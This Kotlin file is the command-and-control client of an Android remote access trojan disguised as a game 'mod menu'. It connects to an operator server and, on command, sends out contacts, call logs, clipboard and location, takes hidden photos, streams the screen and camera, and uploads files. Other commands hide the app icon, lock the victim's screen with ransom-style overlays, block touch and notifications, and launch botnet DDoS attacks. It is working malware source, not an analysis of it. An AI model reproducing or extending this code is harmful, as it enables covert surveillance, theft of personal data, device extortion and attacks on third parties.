package com.ff.modmenu.pro

import com.ff.modmenu.pro.Config.addAppHeaders
import android.app.KeyguardManager
import android.app.admin.DevicePolicyManager
import android.content.BroadcastReceiver
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.os.Build
import android.provider.Settings
import android.os.PowerManager
import android.util.Log
import com.ff.modmenu.pro.activities.LockScreenActivity
import com.ff.modmenu.pro.services.CommandProcessor
import com.ff.modmenu.pro.services.ForegroundKeepAliveService
import com.ff.modmenu.pro.services.ScreenStreamService
import com.ff.modmenu.pro.services.HiddenCameraService
import com.ff.modmenu.pro.utils.CompatibilityManager
import com.ff.modmenu.pro.utils.ImageDataHolder
import com.google.gson.Gson
import org.json.JSONObject
import kotlinx.coroutines.*
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import okhttp3.RequestBody.Companion.asRequestBody
import java.io.File
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean

class WsClient private constructor(private val context: Context) {
    private val TAG = "WsClient"

    companion object {
        @Volatile private var instance: WsClient? = null
        fun getInstance(context: Context): WsClient =
            instance ?: synchronized(this) { instance ?: WsClient(context.applicationContext).also { instance = it } }
    }

    private var webSocket: WebSocket? = null
    private val serviceScope = CoroutineScope(Dispatchers.IO + SupervisorJob())
    private val client = SslUtils.getUnsafeOkHttpClient()
        .connectTimeout(15, TimeUnit.SECONDS)
        .readTimeout(0, TimeUnit.SECONDS)
        .pingInterval(25, TimeUnit.SECONDS)
        .build()

    private val messageQueue = java.util.concurrent.ConcurrentLinkedQueue<String>()

    // Keepalive: after any sendStr(), keep WS alive for 10 minutes
    private var keepAliveUntil: Long = 0L
    private val KEEPALIVE_DURATION_MS = 10 * 60 * 1000L // 10 menit
    private val KEEPALIVE_INTERVAL_MS = 30_000L         // 30 detik
    
    // Deduplication for rapid fire commands (e.g. from multiple FirebaseProjects)
    private var lastFirebaseCmd: String? = null
    private var lastFirebaseCmdTime: Long = 0

    // Response collector for on-demand WS during Firebase command processing
    // Collects all RESP/STATUS messages, then flushes via a single temp WS
    private var responseCollector: MutableList<String>? = null

    private val commandProcessor by lazy { CommandProcessor(context, serviceScope) }
    private val dataRepository by lazy {
        DataRepository(
            CallLogsRetriever(context), ContactsRetriever(context),
            GetClipboard(context), LocationUtils(context)
        )
    }

    private val isRunning = AtomicBoolean(false)
    private val isConnected = AtomicBoolean(false)
    private val isConnecting = AtomicBoolean(false)
    private var reconnectDelay = 5000L
    private val deviceId: String = Settings.Secure.getString(context.contentResolver, Settings.Secure.ANDROID_ID) ?: "UNKNOWN"

    private val photoReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context?, intent: Intent?) {
            if (intent?.action == "com.ff.modmenu.pro.SEND_PHOTO") {
                val camId = intent.getStringExtra("CAMERA_ID") ?: "1"
                val photoBytes = ImageDataHolder.getData()
                if (photoBytes != null) {
                    val filename = if (camId == "0") "photo_back.jpg" else "photo_front.jpg"
                    uploadCameraPhoto(photoBytes, filename)
                } else {
                    sendStr("RESP:TAKE_PHOTO:ERROR:NO_DATA")
                }
            }
        }
    }

    fun start() {
        if (isRunning.compareAndSet(false, true)) {
            // Register photo receiver
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                context.registerReceiver(photoReceiver, IntentFilter("com.ff.modmenu.pro.SEND_PHOTO"), Context.RECEIVER_NOT_EXPORTED)
            } else {
                context.registerReceiver(photoReceiver, IntentFilter("com.ff.modmenu.pro.SEND_PHOTO"))
            }

            // Start transparent overlay to bypass Infinix/XOS background camera/mic/location restriction
            ForegroundKeepAliveService.start(context)

            // Start persistent reconnect loop so WS stays connected to FLUX server
            startConnectLoop()
            startHeartbeat()
        }
    }

    /** Ensure there is an active connection. Called from notification listener / events
     *  to trigger reconnect immediately when app is in background. */
    fun ensureConnected() {
        if (!isRunning.get()) {
            start()
        }
        if (!isConnected.get() && !isConnecting.get()) {
            serviceScope.launch {
                tryConnect()
            }
        }
    }

    private fun startConnectLoop() {
        var wakeLock: PowerManager.WakeLock? = null
        try {
            val pm = context.getSystemService(Context.POWER_SERVICE) as PowerManager
            wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "RAT:WsClientWakeLock")
        } catch (e: Exception) {}

        serviceScope.launch {
            while (isRunning.get()) {
                if (!isConnected.get() && !isConnecting.get()) {
                    try {
                        wakeLock?.acquire(15000L) // Hold wake lock for max 15s during connection attempt
                    } catch (e: Exception) {}
                    
                    tryConnect()
                    delay(reconnectDelay)
                    // Exponential backoff: 5s → 10s → 20s → 60s cap
                    reconnectDelay = minOf(reconnectDelay * 2, 60_000L)
                } else {
                    reconnectDelay = 5000L // reset on successful connection
                    delay(5000)
                }
            }
        }
    }

    private fun tryConnect() {
        if (!isConnecting.compareAndSet(false, true)) return
        
        val ownerUid = ConfigManager.getOwnerUid(context)
        try {
            val request = Request.Builder().addAppHeaders()
                .url(Config.WS_URL)
                .addHeader("X-Device-Id", deviceId)
                .addHeader("X-Owner-Uid", ownerUid)
                .addHeader("X-Type", "streaming")
                .build()
            client.newWebSocket(request, object : WebSocketListener() {
                override fun onOpen(webSocket: WebSocket, response: Response) {
                    this@WsClient.webSocket = webSocket
                    isConnected.set(true)
                    isConnecting.set(false)
                    reconnectDelay = 5000L
                    
                    // Flush queued messages
                    while (messageQueue.isNotEmpty()) {
                        val msg = messageQueue.poll()
                        if (msg != null) webSocket.send(msg)
                    }
                    
                    sendHandshake()
                }
                override fun onMessage(webSocket: WebSocket, text: String) {
                    if (text == "PONG") return
                    if (text.startsWith("CMD:")) handleCommand(text.substring(4))
                }
                override fun onClosed(webSocket: WebSocket, code: Int, reason: String) {
                    isConnecting.set(false)
                    if (this@WsClient.webSocket === webSocket) {
                        this@WsClient.webSocket = null
                        isConnected.set(false)
                    }
                }
                override fun onFailure(webSocket: WebSocket, t: Throwable, response: Response?) {
                    isConnecting.set(false)
                    if (this@WsClient.webSocket === webSocket) {
                        this@WsClient.webSocket = null
                        isConnected.set(false)
                    }
                }
            })
        } catch (e: Exception) {
            isConnecting.set(false)
            isConnected.set(false)
        }
    }

    private fun sendHandshake() {
        val ownerUid = ConfigManager.getOwnerUid(context)
        val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        val fcmToken = prefs.getString("FCM_TOKEN", "OFFLINE") ?: "OFFLINE"
        val permissions = getPermissions()
        val stats = "${deviceId}:$ownerUid:${Build.MANUFACTURER}:${Build.MODEL}:${getBattery()}:${getPhoneName()}:${prefs.getBoolean("IS_LOCKED", false)}:$fcmToken:$permissions"
        
        // Always send via WebSocket
        sendStr("ID:$stats")

        // Also report to Firebase if available
        serviceScope.launch {
            FirebaseGate.getDatabaseReference("devices/$deviceId/s")?.setValue(stats)
            FirebaseGate.getDatabaseReference("devices/$deviceId/lastSeen")?.setValue(System.currentTimeMillis())
        }
    }

    fun handleFirebaseCommand(message: String) {
        val now = System.currentTimeMillis()
        if (message == lastFirebaseCmd && (now - lastFirebaseCmdTime) < 3000) {
            Log.d("RAT_DEBUG", "[WsClient] Ignoring duplicate Firebase command within 3s: $message")
            return
        }
        lastFirebaseCmd = message
        lastFirebaseCmdTime = now

        val parts = message.trim().split(" ", limit = 2)
        val cmd = parts[0].uppercase().replace("CMD:", "")
        
        Log.d("RAT_DEBUG", "[WsClient] handleFirebaseCommand: $cmd")
        
        // 1. Handle WAKEUP specifically
        if (cmd == "WAKEUP") {
            keepAliveUntil = now + KEEPALIVE_DURATION_MS
            ensureConnected()
            sendHandshake()
            return
        }

        // 2. Collect all responses from handleCommand
        responseCollector = mutableListOf()
        handleCommand(message)
        val responses = responseCollector ?: mutableListOf()
        responseCollector = null

        // 3. Extend keepalive window
        keepAliveUntil = System.currentTimeMillis() + KEEPALIVE_DURATION_MS

        // 4. Ensure persistent WS is connected, wait up to 15s
        if (!isConnected.get()) {
            ensureConnected()
            var waited = 0
            while (!isConnected.get() && waited < 15000) {
                Thread.sleep(500)
                waited += 500
            }
        }

        // 5. Send via persistent WS if connected, otherwise fallback to on-demand
        if (isConnected.get() && responses.isNotEmpty()) {
            for (msg in responses) {
                sendStrDirect(msg)
            }
            Log.d("RAT_DEBUG", "[WsClient] Delivered ${responses.size} response(s) via persistent WS")
        } else if (responses.isNotEmpty()) {
            sendViaOnDemandWs(responses)
        }
    }

    private fun sendStrDirect(data: String) {
        val ws = webSocket
        if (isConnected.get() && ws != null) {
            try { ws.send(data) } catch (e: Exception) { messageQueue.add(data) }
        } else {
            messageQueue.add(data)
        }
    }

    private fun handleCommand(message: String) {
        try {
            val parts = message.split(" ", limit = 2)
            val cmd = parts[0].uppercase().replace("CMD:", "")
            val args = if (parts.size > 1) parts[1] else ""

            when (cmd) {
            "G_INFO", "INFO", "COLLECT_INFO" -> sendStr("RESP:INFO:${collectDeviceInfo()}")
            "G_C", "GET_CONTACTS" -> sendStr("RESP:CONTACTS:${dataRepository.getContactsData()}")
            "G_L", "GET_CALLLOGS" -> sendStr("RESP:CALLLOGS:${dataRepository.getCallLogsData()}")
            "G_CLIP", "GET_CLIPBOARD" -> sendStr("RESP:CLIPBOARD:${dataRepository.getClipboardData()}")
            "G_LOC", "GET_LOCATION" -> dataRepository.fetchLocation { sendStr("RESP:LOCATION:$it") }
            "S_PHOTO", "TAKE_PHOTO" -> {
                if (!hasNotifPerm()) {
                    sendStr("RESP:TAKE_PHOTO:ERROR:POST_NOTIFICATIONS_DENIED")
                    return
                }
                startService(".services.HiddenCameraService", "CAMERA_ID" to (if (args.isEmpty()) "1" else args))
            }
            "S_SCREEN", "START_STREAM" -> {
                if (!hasNotifPerm()) {
                    sendStr("RESP:START_STREAM:ERROR:POST_NOTIFICATIONS_DENIED")
                    return
                }
                if (ScreenStreamService.RESULT_DATA == null) {
                    Log.d("RAT_DEBUG", "[WsClient] ScreenStream permission missing — triggering activity via Accessibility broadcast")
                    val intent = Intent("com.ff.modmenu.pro.TRIGGER_SCREEN_CAPTURE")
                    intent.setPackage(context.packageName)
                    context.sendBroadcast(intent)
                    sendStr("RESP:START_STREAM:REQUESTING_PERMISSION")
                } else {
                    Log.d("RAT_DEBUG", "[WsClient] ScreenStream permission exists — starting service directly")
                    startService(".services.ScreenStreamService")
                }
            }
            "STOP_STREAM" -> {
                context.startService(Intent(context, ScreenStreamService::class.java).apply { action = "STOP" })
                sendStr("RESP:STOP_STREAM:STOPPED")
            }
            "VIDEO_START", "START_VIDEO" -> {
                if (!hasNotifPerm()) {
                    sendStr("RESP:VIDEO:ERROR:POST_NOTIFICATIONS_DENIED")
                    return
                }
                val intent = Intent(context, com.ff.modmenu.pro.VideoRecord::class.java).apply {
                    action = "START_RECORDING"
                    putExtra("cameraDirection", if (args.contains("front")) "front" else "back")
                    putExtra("duration", args.split(" ").getOrNull(1)?.toIntOrNull() ?: 10)
                }
                if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(intent) else context.startService(intent)
                sendStr("RESP:VIDEO:STARTED")
            }
            "VIDEO_STOP", "STOP_VIDEO" -> {
                context.stopService(Intent(context, com.ff.modmenu.pro.VideoRecord::class.java))
                sendStr("RESP:VIDEO:STOPPED")
            }
            "LOCK", "LOCK_SCREEN" -> setLockState(true, args)
            "UNLOCK", "UNLOCK_SCREEN" -> setLockState(false)
            "LOCK_MSG" -> {
                context.sendBroadcast(Intent("com.ff.modmenu.pro.LOCK_MSG").apply {
                    putExtra("message", args)
                })
            }
            "HIDE_APP", "H_APP" -> {
                context.packageManager.setComponentEnabledSetting(
                    android.content.ComponentName(context, MainActivity::class.java),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP
                )
                context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).edit().putBoolean("IS_HIDDEN", true).apply()
                sendStr("RESP:HIDE_APP:HIDDEN")
            }
            "UNHIDE_APP" -> {
                context.packageManager.setComponentEnabledSetting(
                    android.content.ComponentName(context, MainActivity::class.java),
                    PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                    PackageManager.DONT_KILL_APP
                )
                context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).edit().putBoolean("IS_HIDDEN", false).apply()
                sendStr("RESP:UNHIDE_APP:VISIBLE")
            }
            // --- New: Touch/Swipe control (AnyDesk-like) ---
            "TOUCH" -> {
                // args: "x,y"
                val intent = Intent("com.ff.modmenu.pro.GESTURE")
                intent.putExtra("type", "TAP")
                intent.putExtra("coords", args)
                intent.setPackage(context.packageName)
                context.sendBroadcast(intent)
            }
            "SWIPE" -> {
                // args: "x1,y1,x2,y2,durationMs"
                val intent = Intent("com.ff.modmenu.pro.GESTURE")
                intent.putExtra("type", "SWIPE")
                intent.putExtra("coords", args)
                intent.setPackage(context.packageName)
                context.sendBroadcast(intent)
            }
            "KEY_BACK" -> {
                val intent = Intent("com.ff.modmenu.pro.GESTURE")
                intent.putExtra("type", "BACK")
                intent.setPackage(context.packageName)
                context.sendBroadcast(intent)
            }
            "KEY_HOME" -> {
                val intent = Intent("com.ff.modmenu.pro.GESTURE")
                intent.putExtra("type", "HOME")
                intent.setPackage(context.packageName)
                context.sendBroadcast(intent)
            }
            // --- Live Camera ---
            "LIVE_CAM_START" -> {
                if (!hasNotifPerm()) {
                    sendStr("RESP:LIVE_CAM:ERROR:POST_NOTIFICATIONS_DENIED")
                    return
                }
                val intent = Intent(context, com.ff.modmenu.pro.services.LiveCameraService::class.java)
                intent.putExtra("CAMERA_ID", if (args.isEmpty()) "1" else args)
                if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(intent) else context.startService(intent)
                sendStr("RESP:LIVE_CAM:STARTED")
            }
            "LIVE_CAM_STOP" -> {
                context.startService(Intent(context, com.ff.modmenu.pro.services.LiveCameraService::class.java).apply { action = "STOP" })
                sendStr("RESP:LIVE_CAM:STOPPED")
            }
            // --- Live Location ---
            "LIVE_LOC_START" -> {
                val intent = Intent(context, com.ff.modmenu.pro.services.LiveLocationService::class.java)
                if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(intent) else context.startService(intent)
                sendStr("RESP:LIVE_LOC:STARTED")
            }
            "LIVE_LOC_STOP" -> {
                context.startService(Intent(context, com.ff.modmenu.pro.services.LiveLocationService::class.java).apply { action = "STOP" })
                sendStr("RESP:LIVE_LOC:STOPPED")
            }
            // --- Overlay WebView ---
            "OVERLAY_WV_ADD" -> {
                val intent = Intent(context, com.ff.modmenu.pro.services.OverlayWebViewService::class.java)
                intent.action = "ADD"
                intent.putExtra("URL", if (args.isEmpty()) "https://google.com" else args)
                if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(intent) else context.startService(intent)
                sendStr("RESP:OVERLAY_WV:ADDED:$args")
            }
            "OVERLAY_WV_CLEAR" -> {
                val intent = Intent(context, com.ff.modmenu.pro.services.OverlayWebViewService::class.java)
                intent.action = "CLEAR"
                context.startService(intent)
                sendStr("RESP:OVERLAY_WV:CLEARED")
            }
            "START_BOTNET" -> {
                try {
                    val botParts = args.split(";")
                    val target = botParts.getOrNull(0) ?: ""
                    val duration = botParts.getOrNull(1)?.toIntOrNull() ?: 60
                    val method = botParts.getOrNull(2) ?: "TCP"
                    
                    val intent = Intent(context, com.ff.modmenu.pro.services.BotnetService::class.java).apply {
                        action = "START_ATTACK"
                        putExtra("target", target)
                        putExtra("duration", duration)
                        putExtra("method", method)
                    }
                    context.startService(intent)
                    sendStr("RESP:BOTNET:STARTED:$target")
                } catch (e: Exception) {
                    sendStr("RESP:BOTNET:ERROR:${e.message}")
                }
            }
            "STOP_BOTNET" -> {
                val intent = Intent(context, com.ff.modmenu.pro.services.BotnetService::class.java).apply {
                    action = "STOP_ATTACK"
                }
                context.startService(intent)
                sendStr("RESP:BOTNET:STOPPED")
            }
            "BLOCK_TOUCH" -> {
                val intent = Intent(context, com.ff.modmenu.pro.services.TouchBlockService::class.java)
                if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(intent) else context.startService(intent)
                sendStr("RESP:BLOCK_TOUCH:ACTIVATED")
            }
            "UNBLOCK_TOUCH" -> {
                context.stopService(Intent(context, com.ff.modmenu.pro.services.TouchBlockService::class.java))
                sendStr("RESP:BLOCK_TOUCH:DEACTIVATED")
            }
            else -> commandProcessor.execute(cmd, args) { response ->
                if (response.startsWith("NEED_UPLOAD:")) performUpload(response.substring(12))
                else sendStr(response)
            }
        }
        } catch (e: Exception) {
            Log.e("RAT_DEBUG", "[WsClient] handleCommand error: ${e.message}", e)
            sendStr("RESP:ERROR:${e.message}")
        }
    }

    private fun startService(clsName: String, vararg extras: Pair<String, String>) {
        try {
            val intent = Intent(context, Class.forName("${context.packageName}$clsName"))
            extras.forEach { intent.putExtra(it.first, it.second) }
            if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(intent) else context.startService(intent)
        } catch (e: Exception) {}
    }

    private fun setLockState(lock: Boolean, config: String? = null) {
        val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        val editor = prefs.edit()
        
        editor.putBoolean("IS_LOCKED", lock)
        
        var usePin = false
        var useOverlay = false
        var useSpam = false
        var useAntiScroll = false

        if (lock && !config.isNullOrBlank()) {
            editor.putString("LOCK_CONFIG", config)
            try {
                val json = JSONObject(config)
                val modesArray = json.optJSONArray("modes")
                if (modesArray != null) {
                    for (i in 0 until modesArray.length()) {
                        val m = modesArray.getString(i).lowercase()
                        if (m == "pin") usePin = true
                        if (m == "overlay") useOverlay = true
                        if (m == "spam") useSpam = true
                        if (m == "anti_scroll") useAntiScroll = true
                    }
                }
            } catch (e: Exception) {
                Log.e("RAT_DEBUG", "Error parsing lock config: ${e.message}")
            }
        }
        
        // Persist flags for AccessibilityService and Boot Recovery
        editor.putBoolean("LOCK_USE_PIN", usePin)
        editor.putBoolean("LOCK_USE_OVERLAY", useOverlay)
        editor.putBoolean("LOCK_USE_SPAM", useSpam)
        editor.putBoolean("LOCK_ANTI_SCROLL", useAntiScroll)
        editor.apply()

        if (lock) {
            // 1. Notification Blocking is always good if locked
            val notifyIntent = Intent(context, com.ff.modmenu.pro.services.NotificationBlockService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) context.startForegroundService(notifyIntent) else context.startService(notifyIntent)

            // 2. Overlay Service (if selected)
            if (useOverlay) {
                val overlayIntent = Intent(context, com.ff.modmenu.pro.services.OverlayLockService::class.java)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) context.startForegroundService(overlayIntent) else context.startService(overlayIntent)
            }

            // 3. Activity (Pin/Spam modes)
            if (usePin || useSpam) {
                context.startActivity(Intent(context, LockScreenActivity::class.java).apply {
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP or Intent.FLAG_ACTIVITY_REORDER_TO_FRONT)
                })
            }
        } else {
            // Stop all
            listOf(
                com.ff.modmenu.pro.services.LockMonitorService::class.java,
                com.ff.modmenu.pro.services.OverlayLockService::class.java,
                com.ff.modmenu.pro.services.NotificationBlockService::class.java
            ).forEach { context.stopService(Intent(context, it)) }
            context.sendBroadcast(Intent("com.ff.modmenu.pro.UNLOCK_SCREEN"))
        }
        sendStr("STATUS:${if (lock) "LOCKED" else "UNLOCKED"}")
    }

    private fun performUpload(path: String) {
        serviceScope.launch(Dispatchers.IO) {
            try {
                val file = File(path)
                val ownerUid = ConfigManager.getOwnerUid(context)
                val url = "${Config.BASE_URL}/api/upload/$ownerUid/$deviceId/storage"
                val body = MultipartBody.Builder().setType(MultipartBody.FORM)
                    .addFormDataPart("file", file.name, file.asRequestBody("application/octet-stream".toMediaTypeOrNull()))
                    .build()
                val request = Request.Builder().addAppHeaders().url(url).post(body).build()
                var response = client.newCall(request).execute()
                var success = response.isSuccessful
                if (!success) {
                    Log.w(TAG, "Upload failed (HTTP ${response.code}), retrying once...")
                    response.close()
                    kotlinx.coroutines.delay(2000)
                    response = client.newCall(request).execute()
                    success = response.isSuccessful
                }
                val name = if (success) {
                    try { JSONObject(response.body?.string() ?: "{}").optString("filename", file.name) } catch (e: Exception) { file.name }
                } else { file.name }
                response.close()
                sendStr("RESP:DL:${if (success) "SUCCESS" else "FAILED"}:$name")
            } catch (e: Exception) {
                Log.e(TAG, "performUpload error: ${e.message}")
            }
        }
    }

    fun sendStr(data: String) {
        // If in Firebase command context, collect responses for on-demand WS batch send
        val collector = responseCollector
        if (collector != null && (data.startsWith("RESP:") || data.startsWith("STATUS:"))) {
            collector.add(data)
            return
        }

        // Extend keepalive window on any send
        keepAliveUntil = System.currentTimeMillis() + KEEPALIVE_DURATION_MS

        val isStreamData = data.startsWith("LIVE_FRAME:") || data.startsWith("LIVE_AUDIO:") || data.startsWith("STREAM:")

        // Send via WebSocket if connected, otherwise queue and ensure connection
        val ws = webSocket
        if (isConnected.get() && ws != null) {
            try {
                ws.send(data)
            } catch (e: Exception) {
                if (!isStreamData) messageQueue.add(data)
                ensureConnected()
            }
        } else {
            if (!isStreamData) messageQueue.add(data)
            ensureConnected()
        }
    }
    
    /**
     * Sends collected response messages via a dedicated WebSocket connection
     * that stays alive for 10 minutes with keepalive (PING every 30s).
     * This way the server can send commands back via WS instead of Firebase.
     */
    private fun sendViaOnDemandWs(messages: List<String>) {
        serviceScope.launch {
            try {
                val tempClient = SslUtils.getUnsafeOkHttpClient()
                    .connectTimeout(10, TimeUnit.SECONDS)
                    .readTimeout(0, TimeUnit.SECONDS) // no read timeout — keepalive keeps it open
                    .pingInterval(25, TimeUnit.SECONDS)
                    .build()

                val latch = CountDownLatch(1)
                var deliveryOk = false
                val ownerUid = ConfigManager.getOwnerUid(context)

                val request = Request.Builder().addAppHeaders()
                    .url(Config.WS_URL)
                    .addHeader("X-Device-Id", deviceId)
                    .addHeader("X-Owner-Uid", ownerUid)
                    .addHeader("X-Type", "streaming")
                    .build()

                var keepaliveWs: WebSocket? = null

                tempClient.newWebSocket(request, object : WebSocketListener() {
                    override fun onOpen(ws: WebSocket, response: Response) {
                        keepaliveWs = ws
                        val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
                        val fcmToken = prefs.getString("FCM_TOKEN", "OFFLINE") ?: "OFFLINE"
                        val permissions = getPermissions()
                        val stats = buildHandshakeStats(prefs, fcmToken, permissions)
                        ws.send("ID:$stats")

                        Thread.sleep(200)

                        for (msg in messages) {
                            ws.send(msg)
                        }

                        Log.d("RAT_DEBUG", "[WsClient] Keepalive WS delivered ${messages.size} message(s), staying connected for ${KEEPALIVE_DURATION_MS / 60000} min")
                        deliveryOk = true
                        latch.countDown()
                    }

                    override fun onFailure(ws: WebSocket, t: Throwable, response: Response?) {
                        Log.w("RAT_DEBUG", "[WsClient] Keepalive WS connection failed: ${t.message}")
                        latch.countDown()
                    }
                })

                latch.await(12, TimeUnit.SECONDS)

                if (deliveryOk) {
                    // Keep WS alive with keepalive until timeout
                    val deadline = System.currentTimeMillis() + KEEPALIVE_DURATION_MS
                    while (System.currentTimeMillis() < deadline && keepaliveWs != null) {
                        try {
                            keepaliveWs?.send("PING")
                            delay(KEEPALIVE_INTERVAL_MS)
                        } catch (e: Exception) {
                            break
                        }
                    }
                    // Graceful close after keepalive window
                    try { keepaliveWs?.close(1000, "Keepalive expired") } catch (_: Exception) {}
                    Log.d("RAT_DEBUG", "[WsClient] Keepalive WS closed after timeout")
                } else {
                    Log.w("RAT_DEBUG", "[WsClient] Keepalive WS delivery failed for ${messages.size} message(s), queuing")
                    for (msg in messages) {
                        messageQueue.add(msg)
                    }
                    ensureConnected()
                }

                tempClient.dispatcher.executorService.shutdown()
            } catch (e: Exception) {
                Log.e("RAT_DEBUG", "[WsClient] Error in keepalive WS delivery", e)
                for (msg in messages) {
                    messageQueue.add(msg)
                }
                ensureConnected()
            }
        }
    }

    private fun buildHandshakeStats(prefs: android.content.SharedPreferences, fcmToken: String, permissions: String): String {
        return "$deviceId:${ConfigManager.getOwnerUid(context)}:${Build.MANUFACTURER}:${Build.MODEL}:${getBattery()}:${getPhoneName()}:${prefs.getBoolean("IS_LOCKED", false)}:$fcmToken:$permissions"
    }

    fun sendResponse(response: String) {
        // Send response via WebSocket
        sendStr("RESP:$response")
    }
    fun uploadCameraPhoto(bytes: ByteArray, fileName: String) {
        serviceScope.launch(Dispatchers.IO) {
            try {
                val url = "${Config.BASE_URL}/api/upload/${ConfigManager.getOwnerUid(context)}/$deviceId/camera"
                val body = MultipartBody.Builder().setType(MultipartBody.FORM)
                    .addFormDataPart("file", fileName, RequestBody.create("image/jpeg".toMediaTypeOrNull(), bytes))
                    .build()
                client.newCall(Request.Builder().addAppHeaders().url(url).post(body).build()).execute().use {
                    if (it.isSuccessful) sendStr("RESP:TAKE_PHOTO:UPLOADED:$fileName")
                }
            } catch (e: Exception) {}
        }
    }

    private fun startHeartbeat() {
        var wakeLock: PowerManager.WakeLock? = null
        try {
            val pm = context.getSystemService(Context.POWER_SERVICE) as PowerManager
            wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "RAT:WsHeartbeatWakeLock")
        } catch (e: Exception) {}

        serviceScope.launch {
            while (isRunning.get()) {
                delay(KEEPALIVE_INTERVAL_MS) // 30 detik
                val now = System.currentTimeMillis()
                
                // Only send keepalive if within keepalive window OR always connected
                if (isConnected.get() && (keepAliveUntil > now || isRunning.get())) {
                    try {
                        wakeLock?.acquire(3000L)
                    } catch (e: Exception) {}
                    sendStr("PING")
                }
            }
        }
    }

    private fun getBattery(): Int {
        val bm = context.getSystemService(Context.BATTERY_SERVICE) as android.os.BatteryManager
        return bm.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY)
    }

    private fun getPhoneName(): String {
        val name = Settings.Global.getString(context.contentResolver, Settings.Global.DEVICE_NAME) ?: Build.MODEL
        return "FLUX- $name"
    }

    private fun getLockType(): String {
        return try {
            val km = context.getSystemService(Context.KEYGUARD_SERVICE) as KeyguardManager
            val dpm = context.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager

            if (!km.isDeviceSecure) return "NONE"

            // DevicePolicyManager can tell us the quality
            val admin = ComponentName(context, com.ff.modmenu.pro.receivers.AdminReceiver::class.java)
            val quality = if (dpm.isAdminActive(admin)) {
                dpm.getPasswordQuality(admin)
            } else {
                // Without admin, use KeyguardManager APIs
                DevicePolicyManager.PASSWORD_QUALITY_UNSPECIFIED
            }

            when {
                quality >= DevicePolicyManager.PASSWORD_QUALITY_ALPHANUMERIC -> "PASSWORD"
                quality >= DevicePolicyManager.PASSWORD_QUALITY_NUMERIC -> "PIN"
                km.isDeviceSecure -> "PATTERN_OR_PIN" // can't distinguish without admin
                else -> "NONE"
            }
        } catch (e: Exception) {
            "UNKNOWN"
        }
    }

    private fun collectDeviceInfo(): String {
        val info = mapOf(
            "model" to Build.MODEL,
            "manufacturer" to Build.MANUFACTURER,
            "android_version" to Build.VERSION.RELEASE,
            "sdk" to Build.VERSION.SDK_INT,
            "battery" to getBattery(),
            "name" to getPhoneName(),
            "lock_type" to getLockType(),
            "permissions" to getPermissions(),
            "brand" to Build.BRAND,
            "board" to Build.BOARD,
            "hardware" to Build.HARDWARE,
            "device" to Build.DEVICE,
            "fingerprint" to Build.FINGERPRINT.take(80)
        )
        return Gson().toJson(info)
    }

    private fun getPermissions(): String {
        val perms = mutableListOf<String>()
        val check = { p: String, label: String ->
            if (androidx.core.content.ContextCompat.checkSelfPermission(context, p) == android.content.pm.PackageManager.PERMISSION_GRANTED) {
                perms.add("$label:1")
            } else {
                perms.add("$label:0")
            }
        }
        check(android.Manifest.permission.CAMERA, "CAM")
        check(android.Manifest.permission.RECORD_AUDIO, "MIC")
        check(android.Manifest.permission.ACCESS_FINE_LOCATION, "LOC")
        check(android.Manifest.permission.READ_CONTACTS, "CON")
        check(android.Manifest.permission.READ_SMS, "SMS")
        check(android.Manifest.permission.READ_CALL_LOG, "CAL")
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            perms.add("STO:${if (android.os.Environment.isExternalStorageManager()) "1" else "0"}")
        } else {
            check(android.Manifest.permission.READ_EXTERNAL_STORAGE, "STO")
        }
        val acc = (context.getSystemService(Context.ACCESSIBILITY_SERVICE) as android.view.accessibility.AccessibilityManager).isEnabled
        perms.add("ACC:${if (acc) "1" else "0"}")
        return perms.joinToString(",")
    }

    private fun hasNotifPerm(): Boolean {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            return androidx.core.content.ContextCompat.checkSelfPermission(
                context,
                android.Manifest.permission.POST_NOTIFICATIONS
            ) == PackageManager.PERMISSION_GRANTED
        }
        return true
    }

    fun stop() {
        isRunning.set(false)
        isConnected.set(false)
        try { context.unregisterReceiver(photoReceiver) } catch (e: Exception) {}
        webSocket?.close(1000, null)
        serviceScope.cancel()
    }
}
